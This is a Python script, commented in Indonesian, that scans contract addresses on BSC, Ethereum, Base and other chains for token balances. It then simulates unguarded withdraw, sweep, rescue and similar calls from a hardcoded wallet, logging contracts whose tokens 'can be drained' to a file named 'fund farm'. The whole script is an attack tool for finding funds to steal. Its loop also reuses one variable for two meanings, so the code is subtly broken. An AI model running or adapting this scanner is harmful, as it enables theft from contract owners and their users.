#!/usr/bin/env python3
'''KONTRAK PENAMPUNG TOKEN: cek saldo token, cari withdraw(address)/sweep(address) tanpa penjaga, uji eth_call.'''
import json, sys, urllib.request, argparse
from pathlib import Path
RPC={56:"https://bsc-rpc.publicnode.com",1:"https://ethereum-rpc.publicnode.com",8453:"https://base-rpc.publicnode.com",
     42161:"https://arbitrum-one-rpc.publicnode.com",10:"https://optimism-rpc.publicnode.com",137:"https://polygon-bor-rpc.publicnode.com"}
TOKEN={56:{"USDT":"0x55d398326f99059fF775485246999027B3197955","USDC":"0x8AC76a51cc950d9822D68b83fE1Ad97B32Cd580d",
           "WBNB":"0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c","BTCB":"0x7130d2A12B9BCbFAe4f2634d864A1Ee1Ce3Ead9c"},
       1:{"USDC":"0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48","WETH":"0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2"},
       8453:{"USDC":"0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913","WETH":"0x4200000000000000000000000000000000000006"}}
UA={"Content-Type":"application/json","User-Agent":"Mozilla/5.0"}
SEL={"withdraw(address)":"0x51cff8d9","sweep(address)":"0x1b9a91a4","rescue(address)":"0x6c2d6e01",
     "collect(address)":"0xa0d1af0c","withdrawToken(address)":"0x1c4009f9","emergencyWithdraw(address)":"0x5c7d6ce1"}
def rpc(ch,m,p,t=15):
    d=json.dumps({"jsonrpc":"2.0","id":1,"method":m,"params":p}).encode()
    try: return json.loads(urllib.request.urlopen(urllib.request.Request(RPC[ch],data=d,headers=UA),timeout=t).read())
    except Exception as e: return {"error":{"message":str(e)[:50]}}
def saldo_token(ch,tok,ad):
    d="0x70a08231"+ad[2:].rjust(64,"0")
    r=rpc(ch,"eth_call",[{"to":tok,"data":d},"latest"])
    try: return int(r["result"],16)
    except Exception: return 0
def main():
    ap=argparse.ArgumentParser(); ap.add_argument("--chain",type=int,default=56); ap.add_argument("--berkas",required=True)
    ap.add_argument("--wallet",default="0xD29314496D1026c9e1b545705A57f26889905828")
    ap.add_argument("--min",type=float,default=1.0,help="nilai token minimal (unit apa adanya)")
    a=ap.parse_args(); ch=a.chain; toks=TOKEN.get(ch,{})
    al=[l.strip().lower() for l in Path(a.berkas).read_text().split("\n") if l.strip().startswith("0x")]
    print(f"chain {ch}: {len(al)} alamat · token dipantau {list(toks)}")
    hasil=[]
    for ad in al:
        pegangan={nama:saldo_token(ch,t,ad) for nama,t in toks.items()}
        pegangan={k:v for k,v in pegangan.items() if v>=a.min}
        if not pegangan: continue
        for nama,sel in SEL.items():
            tok=toks[list(pegangan)[0]]
            h=rpc(ch,"eth_call",[{"from":a.wallet,"to":ad,"data":sel+tok[2:].rjust(64,"0")},"latest"])
            if "result" in h:
                hasil.append({"chain":ch,"addr":ad,"token":nama,"saldo_token":pegangan[nama],"fungsi":nama,"data":sel+tok[2:].rjust(64,"0")})
                print(f"  ✓ {ad} pegang {pegangan[nama]} {nama} · {nama}() LOLOS")
                break
    Path("/root/ladang-dana/TOKEN-OPER.jsonl").open("a").write("".join(json.dumps(x)+"\n" for x in hasil))
    print(f"\n=== {len(hasil)} kontrak bisa dikuras tokennya")
if __name__=="__main__": sys.exit(main())
